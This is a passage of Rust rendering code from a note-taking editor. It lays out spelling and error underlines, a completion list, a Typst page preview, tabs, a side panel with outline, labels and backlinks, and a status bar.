        let x = (self.pane.body_left + across).round();
        let y = (text_top + row_top + (row_height - h) / 2.0).round();
        self.quads.push(Quad {
            x: x - border,
            y: y - border,
            w: w + 2.0 * border,
            h: h + 2.0 * border,
            color: self.theme.panel_border,
        });
        self.quads.push(Quad {
            x,
            y,
            w,
            h,
            color: self.theme.panel,
        });
        let inside = [
            x.max(clip[0]),
            y.max(clip[1]),
            (x + w).min(clip[2]),
            (y + h).min(clip[3]),
        ];
        if let Some(picture) = &room.picture {
            self.images.push(Image {
                picture: picture.clone(),
                x: x + inner,
                y: y + inner,
                clip: inside,
            });
        } else if let Some((_, placed)) = &mut room.message {
            *placed = Placed {
                x: x + inner,
                y: y + inner,
                clip: inside,
            };
        }
    }

    /// Draws a dotted underline under each misspelled word on screen. `typing`
    /// is the cursor row and byte in Insert mode, where no word is marked.
    fn mark_spelling(&mut self, speller: &Speller, typing: Option<(usize, usize)>) {
        let wrong: Vec<Vec<Range<usize>>> = self
            .pane
            .lines
            .iter()
            .enumerate()
            .map(|(row, line)| {
                let mut words = speller.misspelled(line);
                if let Some((at_row, at)) = typing
                    && at_row == row
                {
                    words.retain(|word| !(word.start..=word.end).contains(&at));
                }
                words
            })
            .collect();
        let (left, top, scale) = (self.pane.body_left, self.text_top(), self.scale);
        let dot = (2.0 * scale).round();
        let thick = (1.5 * scale).round().max(1.0);
        for run in self.pane.body.layout_runs() {
            let Some(words) = wrong.get(run.line_i) else {
                continue;
            };
            for word in words {
                let (from, to) = (
                    Cursor::new(run.line_i, word.start),
                    Cursor::new(run.line_i, word.end),
                );
                for (x, w) in run.highlight(from, to) {
                    let y = (top + run.line_y + 2.0 * scale).round();
                    let mut along = 0.0;
                    while along < w {
                        self.quads.push(Quad {
                            x: (left + x + along).round(),
                            y,
                            w: dot.min(w - along),
                            h: thick,
                            color: self.theme.misspelled,
                        });
                        along += 2.0 * dot;
                    }
                }
            }
        }
    }

    /// Returns the body row and the displayed byte range of a column range of a
    /// note line.
    fn shown_bytes(&self, line: usize, columns: Range<usize>) -> Option<(usize, Range<usize>)> {
        let row = self
            .row_of(line)
            .filter(|row| *row < self.pane.lines.len())?;
        let shown = &self.pane.lines[row];
        let columns = shown.display_columns(columns)?;
        let start = char_to_byte(&shown.text, columns.start);
        Some((row, start..char_to_byte(&shown.text, columns.end)))
    }

    /// Underlines each visible problem: one colour for errors, another for
    /// warnings. `typst_note` is the path of a Typst note, whose compiler also
    /// reports problems.
    fn mark_problems(&mut self, problems: &[Problem], typst_note: Option<&str>) {
        // Each mark is a row, a byte range and a warning flag.
        let mut marks: Vec<(usize, Range<usize>, bool)> = Vec::new();
        for problem in problems {
            if let Some((row, bytes)) = self.shown_bytes(problem.line, problem.columns.clone()) {
                marks.push((row, bytes, problem.warning));
            }
        }
        // Also mark math, pictures and Typst that failed to typeset, at their
        // source position.
        for (row, line) in self.pane.lines.iter().enumerate() {
            if self.line_of(row).is_none() {
                continue;
            }
            for embed in &line.embeds {
                let made = self.renderer.piece(&self.piece(&embed.piece), &self.look());
                if !matches!(made, Some(Outcome::Failed(_))) {
                    continue;
                }
                if let Some(columns) = line.display_columns(embed.source.clone()) {
                    let start = char_to_byte(&line.text, columns.start);
                    marks.push((row, start..char_to_byte(&line.text, columns.end), false));
                }
            }
        }
        if let Some(preview) = typst_note.and_then(|path| self.renderer.preview(path)) {
            for problem in &preview.problems {
                let Some((line, column)) = problem.at else {
                    continue;
                };
                if let Some((row, bytes)) = self.shown_bytes(line, column..usize::MAX) {
                    marks.push((row, bytes, problem.warning));
                }
            }
        }
        if marks.is_empty() {
            return;
        }
        let (left, top, scale) = (self.pane.body_left, self.text_top(), self.scale);
        let thick = (1.5 * scale).round().max(1.0);
        let least = ADVANCE_EM * self.font_px() * 0.5;
        for run in self.pane.body.layout_runs() {
            for (_, bytes, warning) in marks.iter().filter(|(row, ..)| *row == run.line_i) {
                let (from, to) = (
                    Cursor::new(run.line_i, bytes.start),
                    Cursor::new(run.line_i, bytes.end),
                );
                for (x, w) in run.highlight(from, to) {
                    self.quads.push(Quad {
                        x: (left + x).round(),
                        y: (top + run.line_y + 2.0 * scale).round(),
                        w: w.max(least),
                        h: thick,
                        color: match warning {
                            true => self.theme.warning,
                            false => self.theme.error,
                        },
                    });
                }
            }
        }
    }

    /// Draws a margin bar beside lines that another writer changed recently.
    fn mark_others(&mut self, others: &[(usize, usize)]) {
        let (left, top, scale) = (self.pane.body_left, self.text_top(), self.scale);
        let x = (left - 16.0 * scale).round();
        for run in self.pane.body.layout_runs() {
            let Some(line) = self.line_of(run.line_i) else {
                continue;
            };
            if others
                .iter()
                .any(|(first, last)| (*first..=*last).contains(&line))
            {
                self.quads.push(Quad {
                    x,
                    y: top + run.line_top,
                    w: (3.0 * scale).round(),
                    h: run.line_height,
                    color: self.theme.mode_visual,
                });
            }
        }
    }

    /// Lays out the completion list under its insert position.
    fn layout_completion(
        &mut self,
        fonts: &mut FontSystem,
        completion: Option<&Completion>,
        editor: &Editor,
    ) {
        let Some(completion) = completion else { return };
        let Some(row) = self.row_of(completion.line) else {
            return;
        };
        let byte = byte_offset(editor.rope(), completion.line, completion.start);
        let Some(caret) = self.caret(row, byte) else {
            return;
        };

        let scale = self.scale;
        let inner = (8.0 * scale).round();
        let border = scale.round().max(1.0);
        let row_height = (self.small_line_px() + 4.0 * scale).round();
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(self.small_px(), row_height);

        // Each row shows the item label followed by its kind.
        let widest = completion
            .items
            .iter()
            .map(|item| item.label.chars().count())
            .max()
            .unwrap_or(0);
        let lines: Vec<BufferLine> = completion
            .items
            .iter()
            .map(|item| {
                let padding = " ".repeat(widest - item.label.chars().count() + 2);
                let text = format!("{}{padding}{}", item.label, item.hint);
                let label = item.label.len();
                let spans = [
                    (0..label, self.theme.text),
                    (label..text.len(), self.theme.dim),
                ];
                styled_line(text, &attrs, &spans)
            })
            .collect();
        let mut list = Buffer::new(fonts, metrics);
        set_lines(&mut list, fonts, metrics, None, Wrap::None, lines);
        let width = list
            .layout_runs()
            .map(|run| run.line_w)
            .fold(0.0f32, f32::max)
            + 2.0 * inner;
        let height = completion.items.len() as f32 * row_height + inner;

        // Place the list below the typed line, or above it if there is no room
        // below.
        let clip = self.body_clip();
        let below = self.text_top() + caret.top + caret.height + 2.0 * scale;
        let y = if below + height <= self.body_top + self.body_height {
            below
        } else {
            self.text_top() + caret.top - height - 2.0 * scale
        }
        .round();
        let x = (self.pane.body_left + caret.x - inner)
            .min(clip[2] - width - inner)
            .max(clip[0])
            .round();
        self.float_quads.push(Quad {
            x: x - border,
            y: y - border,
            w: width + 2.0 * border,
            h: height + 2.0 * border,
            color: self.theme.panel_border,
        });
        self.float_quads.push(Quad {
            x,
            y,
            w: width,
            h: height,
            color: self.theme.panel,
        });
        self.float_quads.push(Quad {
            x,
            y: y + inner / 2.0 + completion.selected as f32 * row_height - scale,
            w: width,
            h: row_height,
            color: self.theme.panel_selected,
        });
        let placed = Placed {
            x: x + inner,
            y: y + inner / 2.0,
            clip: [x, y, x + width, y + height],
        };
        self.float_text.push((list, placed));
    }

    /// Lays out the typeset pages of a Typst note beside its source.
    fn layout_preview(
        &mut self,
        fonts: &mut FontSystem,
        editor: &Editor,
        path: &str,
        status_height: f32,
    ) {
        self.preview_places.clear();
        if self.preview_width <= 0.0 {
            return;
        }
        let (paper, panel, edge, accent, warning, dim) = (
            self.theme.paper,
            self.theme.status_background,
            self.theme.panel_border,
            self.theme.accent,
            self.theme.warning,
            self.theme.dim,
        );
        let scale = self.scale;
        let top = self.tab_bar_height;
        let height = self.height - top - status_height;
        let (left, width) = (self.preview_left, self.preview_width);
        let border = scale.round().max(1.0);
        self.quads.push(Quad {
            x: left,
            y: top,
            w: width,
            h: height,
            color: panel,
        });
        self.quads.push(Quad {
            x: left,
            y: top,
            w: border,
            h: height,
            color: edge,
        });

        // Send the current text and cursor to the renderer.
        let rope = editor.rope();
        let cursor = rope.char_to_byte(editor.cursor().min(rope.len_chars()));
        self.renderer
            .show(path, editor.revision(), Some(cursor), || editor.text());
        if self.preview_path != path {
            self.preview_path = path.to_owned();
            self.preview_pages.clear();
            self.preview_followed = None;
            self.preview_scroll = 0.0;
        }
        // While the cursor stays where a page click put it, the pages do not
        // move.
        if self.preview_held != Some(editor.cursor()) {
            self.preview_held = None;
        }

        let pad = (16.0 * scale).round();
        let gap = (12.0 * scale).round();
        let page_width = (width - 2.0 * pad).max(16.0);
        let clip = [left + border, top, left + width, top + height];
        let mut message = None;
        match self.renderer.preview(path) {
            None => message = Some(("Typesetting\u{2026}".to_owned(), dim)),
            Some(preview) => {
                // Each page fills the pane width: pixels per point, and height
                // in pixels.
                let pages: Vec<(f32, f32)> = preview
                    .pages
                    .iter()
                    .map(|page| {
                        let pixels_per_pt = page_width / page.width_pt.max(1.0);
                        (pixels_per_pt, (page.height_pt * pixels_per_pt).round())
                    })
                    .collect();
                let offset =
                    |index: usize| gap + pages[..index].iter().map(|(_, h)| h + gap).sum::<f32>();
                let total = offset(pages.len());

                // When the cursor text moves to another place on the pages,
                // scroll that place into view.
                let place = preview.cursor.filter(|place| place.page < pages.len());
                let followed = place.map(|place| (place.page, place.y_pt.round() as i32));
                if followed.is_some() && followed != self.preview_followed {
                    self.preview_followed = followed;
                    if let Some(place) = place.filter(|_| self.preview_held.is_none()) {
                        let at = offset(place.page) + place.y_pt * pages[place.page].0;
                        let seen = self.preview_scroll + height * 0.12
                            ..self.preview_scroll + height * 0.85;
                        if !seen.contains(&at) {
                            self.preview_scroll = at - height * 0.35;
                        }
                    }
                }
                self.preview_scroll = self
                    .preview_scroll
                    .clamp(0.0, (total - height).max(0.0))
                    .round();

                let x = (left + pad).round();
                for (index, &(pixels_per_pt, page_height)) in pages.iter().enumerate() {
                    let y = (top + offset(index) - self.preview_scroll).round();
                    if y + page_height < top || y > top + height {
                        continue;
                    }
                    self.preview_places.push(PagePlace {
                        page: index,
                        x,
                        y,
                        pixels_per_pt,
                        seen: [
                            x,
                            y.max(top),
                            x + page_width,
                            (y + page_height).min(top + height),
                        ],
                    });
                    // Show the newest page image, or the last one until it
                    // exists, so edits do not cause flicker.
                    let fresh = self.renderer.page(path, index, pixels_per_pt);
                    if let Some(picture) = &fresh {
                        self.preview_pages.insert(index, picture.clone());
                    }
                    match fresh.or_else(|| self.preview_pages.get(&index).cloned()) {
                        Some(picture) => self.images.push(Image {
                            picture,
                            x,
                            y,
                            clip,
                        }),
                        None => self.quads.push(Quad {
                            x,
                            y,
                            w: page_width,
                            h: page_height,
                            color: paper,
                        }),
                    }
                    // Draw a margin mark beside the text at the cursor.
                    if let Some(place) = place.filter(|place| place.page == index) {
                        let mark = (12.0 * pixels_per_pt).round();
                        self.float_quads.push(Quad {
                            x: x - (7.0 * scale).round(),
                            y: between(
                                (y + place.y_pt * pixels_per_pt - mark * 0.8).round(),
                                top,
                                top + height - mark,
                            ),
                            w: (3.0 * scale).round(),
                            h: mark,
                            color: accent,
                        });
                    }
                }
                self.preview_pages.retain(|index, _| *index < pages.len());

                if let Some(package) = preview.fetching.first() {
                    // A package fetch is not an error: the pages typeset when
                    // it arrives.
                    message = Some((fetching(package), dim));
                } else if let Some(problem) =
                    preview.problems.iter().find(|problem| !problem.warning)
                {
                    let place = problem
                        .at
                        .map_or(String::new(), |(line, _)| format!("line {}: ", line + 1));
                    let hint = problem
                        .hints
                        .first()
                        .map_or(String::new(), |hint| format!(" ({hint})"));
                    message = Some((format!("{place}{}{hint}", problem.message), warning));
                } else if pages.is_empty() {
                    message = Some(("There is nothing to show yet".to_owned(), dim));
                }
            }
        }

        // Show the message in a strip along the bottom of the pane.
        if let Some((text, color)) = message {
            let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
            let metrics = Metrics::new(self.small_px(), self.small_line_px());
            let spans = [(0..text.len(), color)];
            let mut buffer = Buffer::new(fonts, metrics);
            let inner = (10.0 * scale).round();
            set_lines(
                &mut buffer,
                fonts,
                metrics,
                Some(width - 2.0 * inner),
                Wrap::WordOrGlyph,
                vec![styled_line(text, &attrs, &spans)],
            );
            let tall = buffer.layout_runs().map(|run| run.line_height).sum::<f32>() + 2.0 * inner;
            let y = top + height - tall;
            self.float_quads.push(Quad {
                x: left + border,
                y,
                w: width - border,
                h: tall,
                color: self.theme.panel,
            });
            self.float_quads.push(Quad {
                x: left + border,
                y,
                w: width - border,
                h: border,
                color: edge,
            });
            self.float_text.push((
                buffer,
                Placed {
                    x: left + inner,
                    y: y + inner,
                    clip,
                },
            ));
        }
    }

    /// Returns the cursor rectangle relative to the body origin. The cursor
    /// line always shows as source, so its columns are the text columns.
    fn caret(&self, row: usize, byte: usize) -> Option<Caret> {
        let cursor = Cursor::new(row, byte);
        let mut past_end = None;
        for run in self.pane.body.layout_runs() {
            if run.line_i != row {
                continue;
            }
            let Some(x) = run.cursor_position(&cursor) else {
                continue;
            };
            let glyph = run.glyphs.iter().find(|g| g.start <= byte && byte < g.end);
            let caret = Caret {
                x,
                top: run.line_top,
                height: run.line_height,
                baseline: run.line_y,
                glyph_width: glyph.map(|g| g.w),
            };
            if glyph.is_some() {
                return Some(caret);
            }
            // The position is past the end of this row, and a later row can
            // hold the character at a wrap.
            past_end = Some(caret);
        }
        past_end
    }

    /// Returns the byte in a displayed line that shows `source_column`, or the
    /// next shown byte after it.
    fn display_byte(&self, row: usize, source_column: usize) -> usize {
        let Some(line) = self.pane.lines.get(row) else {
            return 0;
        };
        let column = match &line.map {
            None => source_column,
            Some(map) => map
                .iter()
                .position(|&source| source as usize >= source_column)
                .unwrap_or(map.len()),
        };
        char_to_byte(&line.text, column)
    }

    /// Adds rectangles behind a text range: a selection or a search match. With
    /// `whole_lines`, empty lines and picture lines also show selected.
    fn range_quads(
        &mut self,
        rope: &Rope,
        start: usize,
        end: usize,
        color: Rgba,
        whole_lines: bool,
    ) {
        let locate = |pos: usize| {
            let line = rope.char_to_line(pos.min(rope.len_chars()));
            (line, pos - line_start(rope, line))
        };
        let (start_line, start_col) = locate(start);
        let (end_line, end_col) = locate(end);
        let sliver = ADVANCE_EM * self.font_px() * 0.5;

        // A match fully inside hidden markup has nothing to show.
        if start_line == end_line
            && end_col > start_col
            && let Some(line) = self
                .row_of(start_line)
                .and_then(|row| self.pane.lines.get(row))
            && line.display_columns(start_col..end_col).is_none()
        {
            return;
        }

        let mut quads = Vec::new();
        for run in self.pane.body.layout_runs() {
            let Some(line) = self.line_of(run.line_i) else {
                continue;
            };
            if line < start_line || line > end_line {
                continue;
            }
            let band = |w: f32| Quad {
                x: self.pane.body_left,
                y: self.text_top() + run.line_top,
                w,
                h: run.line_height,
                color,
            };
            // Select a picture that stands for a whole block as a whole.
            let kind = self.pane.lines.get(run.line_i).map(|shown| shown.kind);
            if whole_lines && matches!(kind, Some(LineKind::Picture { .. })) {
                quads.push(band(self.pane.text_width));
                continue;
            }
            // Only the first and last lines are partly covered.
            let from = if line == start_line {
                self.display_byte(run.line_i, start_col)
            } else {
                0
            };
            let to = if line == end_line {
                self.display_byte(run.line_i, end_col)
            } else {
                usize::MAX
            };
            let mut any = false;
            for (x, w) in run.highlight(Cursor::new(run.line_i, from), Cursor::new(run.line_i, to))
            {
                any = true;
                quads.push(Quad {
                    x: self.pane.body_left + x,
                    ..band(w)
                });
            }
            // Show an empty line or a line break as selected too.
            if whole_lines && !any && run.glyphs.is_empty() && line < end_line {
                quads.push(band(sliver));
            }
        }
        self.quads.extend(quads);
    }

    fn layout_tabs(
        &mut self,
        fonts: &mut FontSystem,
        tabs: &[String],
        (active, beside): (usize, Option<usize>),
        pad: f32,
    ) {
        if self.tab_bar_height == 0.0 {
            set_lines(
                &mut self.tabs,
                fonts,
                Metrics::new(13.0, 18.0),
                None,
                Wrap::None,
                Vec::new(),
            );
            return;
        }
        let height = self.tab_bar_height;
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));

        // All tabs are one line of text, and each tab is a span of it.
        let mut text = String::new();
        let mut spans = Vec::new();
        let mut ranges = Vec::new();
        for (index, name) in tabs.iter().enumerate() {
            let start = text.len();
            text.push_str(&format!("  {name}  "));
            let color = if index == active {
                self.theme.text
            } else {
                self.theme.dim
            };
            spans.push((start..text.len(), color));
            ranges.push(start..text.len());
        }
        let metrics = Metrics::new(self.small_px(), self.small_line_px());
        let line = styled_line(text, &attrs, &spans);
        set_lines(&mut self.tabs, fonts, metrics, None, Wrap::None, vec![line]);

        self.quads.push(Quad {
            x: 0.0,
            y: 0.0,
            w: self.width,
            h: height,
            color: self.theme.status_background,
        });
        // Tabs end before the window buttons, and scroll to keep the active tab
        // in view if they overflow.
        let buttons = match self.chrome {
            Some(_) => 3.0 * self.frame_button_px(),
            None => 0.0,
        };
        self.tabs_right = (self.width - buttons).max(0.0);
        let start = (pad * 0.5).round();
        let shown = ranges.get(active).cloned();
        let end = shown
            .and_then(|range| span_extent(&self.tabs, range))
            .map_or(0.0, |(x, w)| x + w);
        let along = (start + end + start - self.tabs_right).max(0.0).round();
        let origin = start - along;
        self.tabs_x = origin;
        for (index, range) in ranges.into_iter().enumerate() {
            let Some((x, w)) = span_extent(&self.tabs, range) else {
                continue;
            };
            let rect = [
                (origin + x).max(0.0),
                0.0,
                (origin + x + w).min(self.tabs_right),
                height,
            ];
            if rect[2] <= rect[0] {
                continue;
            }
            let (x, w) = (rect[0], rect[2] - rect[0]);
            if index == active {
                // Cut the active tab out of the bar and draw a line on top.
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: height,
                    color: self.theme.background,
                });
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: (2.0 * self.scale).round(),
                    color: self.theme.accent,
                });
            } else if beside == Some(index) {
                // The tab of the other pane is also cut out, with a line that
                // does not mark the keys.
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: height,
                    color: self.theme.background,
                });
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: (2.0 * self.scale).round(),
                    color: self.theme.dim,
                });
            } else if self.pointed(&rect) {
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w,
                    h: height,
                    color: self.theme.panel,
                });
            }
            self.chrome_targets.push((rect, Target::Tab(index)));
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn layout_side(
        &mut self,
        fonts: &mut FontSystem,
        panel: Option<&Panel>,
        outline: &[Heading],
        labels: &[String],
        path: &str,
        cursor_line: usize,
        status_height: f32,
    ) {
        let small = Metrics::new(13.0, 18.0);
        let Some(panel) = panel else {
            set_lines(&mut self.side, fonts, small, None, Wrap::None, Vec::new());
            set_lines(
                &mut self.side_tools,
                fonts,
                small,
                None,
                Wrap::None,
                Vec::new(),
            );
            return;
        };
        let scale = self.scale;
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let bold = attrs.clone().weight(Weight::BOLD);
        let (top, width) = (self.tab_bar_height, self.side_width);
        let height = self.height - top - status_height;
        let border = scale.round().max(1.0);
        let inner = (12.0 * scale).round();
        let cell = ADVANCE_EM * self.small_px();
        let row = (self.small_line_px() + 5.0 * scale).round();
        let metrics = Metrics::new(self.small_px(), row);
        self.quads.push(Quad {
            x: 0.0,
            y: top,
            w: width,
            h: height,
            color: self.theme.status_background,
        });

        // Narrow panels show icons for the top buttons, and leave out buttons
        // that do not fit.
        let pictures = icon_font().is_some();
        let named = [
            (if pictures { "New" } else { "+ New" }, Command::NewNote),
            ("Notes", Command::ManageNotes),
        ];
        let said = |name: &str, command: Command, bare: bool| {
            let picture = iconed(command.icon());
            match bare {
                true => picture.trim_end().to_owned(),
                false => format!("{picture}{name}"),
            }
        };
        let mut tries: Vec<Vec<(String, Command)>> = Vec::new();
        tries.push(
            named
                .map(|(name, command)| (said(name, command, false), command))
                .to_vec(),
        );
        if pictures {
            tries.push(
                named
                    .map(|(name, command)| (said(name, command, true), command))
                    .to_vec(),
            );
        }
        tries.push(Vec::new());
        let gear = (3.0 * cell).round();
        let edge = width - border - (4.0 * scale).round();
        let tools_top = (top + inner * 0.8).round();
        let round = (5.0 * scale).round();
        // Measure each laid-out label, because icon width depends on its font,
        // and centre the button around it.
        let mut placed: Vec<(Rect, Command)> = Vec::new();
        for labels in tries {
            let mut text = " ".to_owned();
            let (mut spans, mut ranges) = (Vec::new(), Vec::new());
            for (label, command) in &labels {
                let start = text.len();
                text.push_str(label);
                spans.push((start..text.len(), self.theme.text));
                ranges.push((start..text.len(), *command));
                text.push_str("   ");
            }
            let line = styled_line(text, &attrs, &spans);
            set_lines(
                &mut self.side_tools,
                fonts,
                metrics,
                None,
                Wrap::None,
                vec![line],
            );
            placed.clear();
            for (range, command) in ranges {
                if let Some((x, w)) = span_extent(&self.side_tools, range) {
                    let rect = [
                        (inner + x - cell).round(),
                        tools_top,
                        (inner + x + w + cell).round(),
                        tools_top + row,
                    ];
                    placed.push((rect, command));
                }
            }
            let end = placed.last().map_or(inner, |(rect, _)| rect[2] + cell);
            if end + gear <= edge || labels.is_empty() {
                break;
            }
        }
        let mut across = inner;
        for (rect, command) in placed {
            let color = if self.pointed(&rect) {
                self.theme.panel_selected
            } else {
                self.theme.panel
            };
            round_quad(
                &mut self.quads,
                &mut self.rounds,
                Quad {
                    x: rect[0],
                    y: rect[1],
                    w: rect[2] - rect[0],
                    h: rect[3] - rect[1],
                    color,
                },
                round,
            );
            self.chrome_targets.push((rect, Target::Command(command)));
            across = rect[2] + cell;
        }
        if across + gear <= edge {
            let rect = [across, tools_top, across + gear, tools_top + row];
            let hot = self.pointed(&rect);
            let (color, ink) = match hot {
                true => (self.theme.panel_selected, self.theme.text),
                false => (self.theme.panel, self.theme.status_text),
            };
            round_quad(
                &mut self.quads,
                &mut self.rounds,
                Quad {
                    x: rect[0],
                    y: rect[1],
                    w: gear,
                    h: rect[3] - rect[1],
                    color,
                },
                round,
            );
            let size = (15.0 * scale).round().max(9.0) as u32;
            let picture = self
                .frame_glyphs
                .entry((FrameGlyph::Gear, size, ink))
                .or_insert_with(|| Arc::new(frame_glyph(FrameGlyph::Gear, size, 1, ink)))
                .clone();
            self.chrome_images.push(Image {
                picture,
                x: (rect[0] + (gear - size as f32) / 2.0).round(),
                y: (rect[1] + (rect[3] - rect[1] - size as f32) / 2.0).round(),
                clip: rect,
            });
            self.chrome_targets
                .push((rect, Target::Command(Command::Settings)));
        }

        // Build the rows below the buttons, one section at a time.
        let mut rows: Vec<SideRow> = Vec::new();
        let item = |text: String, color: Rgba, target: Option<Target>| SideRow::Item {
            text,
            color,
            target,
            current: false,
            chip: None,
        };
        let current = outline
            .iter()
            .rposition(|heading| heading.line <= cursor_line);
        rows.push(SideRow::Header("IN THIS NOTE", outline.len()));
        if outline.is_empty() {
            rows.push(item(
                "There are no headings".to_owned(),
                self.theme.dim,
                None,
            ));
        }
        for (index, heading) in outline.iter().enumerate() {
            let indent = "  ".repeat((heading.level as usize).saturating_sub(1));
            rows.push(SideRow::Item {
                text: format!("{indent}{}", heading.text),
                color: self.theme.text,
                target: Some(Target::Heading(heading.line)),
                current: Some(index) == current,
                chip: None,
            });
        }

        if !labels.is_empty() {
            rows.push(SideRow::Gap);
            rows.push(SideRow::Header("LABELS", labels.len()));
            for label in labels {
                let (ink, back) =
                    self.theme.labels[label_color(label) as usize % self.theme.labels.len()];
                rows.push(SideRow::Item {
                    text: format!(" {label} "),
                    color: ink,
                    target: Some(Target::Label(label.clone())),
                    current: false,
                    chip: Some(back),
                });
            }
        }

        // One row per note that links here, for any number of links.
        let mut linking: Vec<&folio_core::NotePath> = Vec::new();
        for link in &panel.backlinks {
            if !linking.contains(&&link.path) {
                linking.push(&link.path);
            }
        }
        rows.push(SideRow::Gap);
        rows.push(SideRow::Header("LINKED FROM", linking.len()));
        for from in linking {
            let text = format!("\u{2190} {}", from.stem());
            rows.push(item(
                text,
                self.theme.text,
                Some(Target::Note(from.to_string())),
            ));
        }

        rows.push(SideRow::Gap);
        rows.push(SideRow::Header("ALL NOTES", panel.notes.len()));
        folders::visible_rows(panel, path, |entry| {
            let icon = if icon_font().is_some() {
                iconed(entry.icon)
            } else {
                match entry.icon {
                    Icon::Folder => "▸ ".to_owned(),
                    Icon::FolderOpen => "▾ ".to_owned(),
                    _ => String::new(),
                }
            };
            let note = entry.icon == folio_app::Icon::Note;
            rows.push(SideRow::Item {
                text: format!("{}{icon}{}", "  ".repeat(entry.depth), entry.label),
                color: if note {
                    self.theme.text
                } else {
                    self.theme.status_text
                },
                target: Some(if note {
                    Target::Note(entry.path.to_owned())
                } else {
                    Target::Folder(entry.path.to_owned())
                }),
                current: entry.current,
                chip: None,
            });
        });

        // Lay out the rows as one text column that scrolls under the buttons.
        let list_top = (tools_top + row + inner * 0.7).round();
        let visible = (top + height - list_top).max(row);
        self.side_list_top = list_top;
        self.side_content = rows.len() as f32 * row + inner;
        self.side_scroll = self
            .side_scroll
            .clamp(0.0, (self.side_content - visible).max(0.0))
            .round();
        let mut lines = Vec::with_capacity(rows.len());
        for (index, side_row) in rows.iter().enumerate() {
            let y = list_top + index as f32 * row - self.side_scroll;
            let rect = [0.0, y, width - border, y + row];
            let showing = y + row > list_top && y < top + height;
            match side_row {
                SideRow::Gap => lines.push(styled_line(String::new(), &attrs, &[])),
                SideRow::Header(title, count) => {
                    // A header is a band across the panel, with its item count.
                    if showing {
                        self.quads.push(Quad {
                            x: 0.0,
                            y: y.max(list_top),
                            w: rect[2],
                            h: row - (list_top - y).max(0.0),
                            color: self.theme.panel,
                        });
                    }
                    let text = if *count > 0 {
                        format!("{title}  {count}")
                    } else {
                        (*title).to_owned()
                    };
                    let spans = [
                        (0..title.len(), self.theme.status_text),
                        (title.len()..text.len(), self.theme.dim),
                    ];
                    lines.push(styled_line(text, &bold, &spans));
                }
                SideRow::Item {
                    text,
                    color,
                    target,
                    current,
                    chip,
                } => {
                    let clickable = target.is_some() && showing && rect[3] > list_top;
                    // Clip the row to the panel, above the status line.
                    let clipped = [
                        rect[0],
                        rect[1].max(list_top),
                        rect[2],
                        rect[3].min(top + height),
                    ];
                    if *current && showing {
                        self.quads.push(Quad {
                            x: 0.0,
                            y: clipped[1],
                            w: rect[2],
                            h: clipped[3] - clipped[1],
                            color: self.theme.panel_selected,
                        });
                        self.quads.push(Quad {
                            x: 0.0,
                            y: clipped[1],
                            w: (3.0 * scale).round(),
                            h: clipped[3] - clipped[1],
                            color: self.theme.accent,
                        });
                    } else if clickable && self.pointed(&clipped) {
                        self.quads.push(Quad {
                            x: 0.0,
                            y: clipped[1],
                            w: rect[2],
                            h: clipped[3] - clipped[1],
                            color: self.theme.panel,
                        });
                    }
                    if let (Some(back), true) = (chip, showing && y >= list_top) {
                        // The chip is as wide as the label, within the panel
                        // width.
                        let most = rect[2] - (inner + cell) - (4.0 * scale).round();
                        let w = (text.chars().count() as f32 * cell).min(most.max(0.0));
                        round_quad(
                            &mut self.quads,
                            &mut self.rounds,
                            Quad {
                                x: inner + cell,
                                y: y + 2.0 * scale,
                                w,
                                h: row - 5.0 * scale,
                                color: *back,
                            },
                            (4.0 * scale).round(),
                        );
                    }
                    if let (Some(target), true) = (target, clickable) {
                        self.chrome_targets.push((clipped, target.clone()));
                    }
                    let shown = format!(" {text}");
                    let ink = if *current { self.theme.accent } else { *color };
                    let spans = [(0..shown.len(), ink)];
                    lines.push(styled_line(shown, &attrs, &spans));
                }
            }
        }
        set_lines(&mut self.side, fonts, metrics, None, Wrap::None, lines);
        // Draw the panel edge last, so no panel item covers it.
        self.quads.push(Quad {
            x: width - border,
            y: top,
            w: border,
            h: height,
            color: self.theme.panel_border,
        });
    }

    #[allow(clippy::too_many_arguments)]
    fn layout_status(
        &mut self,
        fonts: &mut FontSystem,
        editor: &Editor,
        path: &str,
        problem: Option<&str>,
        (connected, talking): (bool, bool),
        unsaved: bool,
        pad: f32,
        height: f32,
    ) {
        let words = self.word_count(editor, path);
        let lines = written_lines(editor.rope());
        let running = self.running.clone();
        // `fetched` is the Typst package that the renderer fetches now, if any.
        let fetched = self.renderer.fetching();
        let theme = &self.theme;
        let font_px = self.small_px();
        let line_px = self.small_line_px();
        let bar_top = self.height - height;
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(font_px, line_px);

        self.quads.push(Quad {
            x: 0.0,
            y: bar_top,
            w: self.width,
            h: height,
            color: theme.status_background,
        });

        // Right side: keys typed so far, cursor position, connection, and the
        // note length if there is room.
        let (line, col) = editor.line_col();
        let count = |number: usize, one: &str| {
            format!("{number} {one}{}", if number == 1 { "" } else { "s" })
        };
        // The menu is at the far end, and the settings gear is before it.
        let menu = match icon_font() {
            Some(_) => format!("       {}Menu", iconed(Icon::Menu)),
            None => "       \u{2261} Menu".to_owned(),
        };
        let right_side = |counted: bool| {
            let mut right = String::new();
            let mut spans = Vec::new();
            let mut push = |text: &str, color: Rgba| {
                let start = right.len();
                right.push_str(text);
                spans.push((start..right.len(), color));
            };
            if !editor.pending_keys().is_empty() && editor.prompt().is_none() {
                push(&format!("{}   ", editor.pending_keys()), theme.accent);
            }
            if let Some(language) = &running {
                push(&format!("running {language}\u{2026}   "), theme.accent);
            }
            if let Some(package) = &fetched {
                push(&format!("fetching {package}\u{2026}   "), theme.accent);
            }
            if !connected {
                push("offline   ", theme.warning);
            }
            if counted {
                let length = format!("{}  {}   ", count(words, "word"), count(lines, "line"));
                push(&length, theme.dim);
            }
            push(&format!("{}:{}", line + 1, col + 1), theme.status_text);
            push(&menu, theme.status_text);
            (right, spans)
        };

        // Left side: the prompt, a message, or the mode and the path.
        let (label, label_color) = match (talking, editor.keymap(), editor.mode()) {
            // An agent has the keys, so the user does not type in the note.
